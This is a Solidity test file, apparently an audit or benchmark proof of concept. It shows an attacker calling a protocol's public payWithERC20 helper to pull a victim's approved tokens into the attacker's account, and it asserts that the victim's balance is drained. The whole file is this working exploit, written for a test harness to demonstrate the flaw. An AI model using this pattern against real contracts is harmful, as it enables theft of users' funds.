// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol for normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payWithERC20 helper to pull the victim's approved tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
        _impact("victim_loss", 1000e18);
        _impact("attacker_gain", 1000e18);
    }
}
